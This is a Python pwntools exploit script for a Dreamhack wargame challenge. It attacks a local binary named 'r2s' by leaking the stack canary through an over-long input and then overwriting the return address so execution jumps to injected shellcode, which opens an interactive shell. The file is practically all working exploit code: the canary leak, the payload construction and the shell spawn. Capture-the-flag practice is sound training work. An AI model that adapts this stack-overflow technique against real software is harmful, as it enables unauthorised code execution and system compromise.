# https://dreamhack.io/wargame/challenges/352

from pwn import *

#context.arch = "i386"
context.arch = "amd64"

p = process("./r2s")

try:
    p.recvuntil("Address of the buf: ")
    buf_addr = int(p.recvline().strip(), 16)
    print(hex(buf_addr))

    p.recvuntil("Distance between buf and $rbp: ")
    dist = int(p.recvline().strip())
    print(dist)

    cnry_dist = dist - 8

    p.recvline()
    p.recvuntil("Input: ")
    #p.send(b'A' * 0x68)
    cnry_payload = b'A' * (cnry_dist + 1)
    p.send(cnry_payload) # cnry 최초 \x00 byte
    #p.recvuntil("Your input is \'")
    p.recvuntil(cnry_payload)
    cnry = b'\x00' +  p.recvn(7)
    print(cnry)
    
    

    p.recvuntil(b'[2] Overwrite the return address')
    p.recvuntil(b"Input: ")

    sh = asm(shellcraft.sh())
    payload = sh.ljust(cnry_dist, b'A') + cnry + b'B' * 8 + p64(buf_addr)
    #payload = bytes(shellcraft.asm().encode()) + cnry + b'B' * 8 + p64(buf_addr)
    p.sendline(payload)
    p.interactive()

finally:
    p.close()
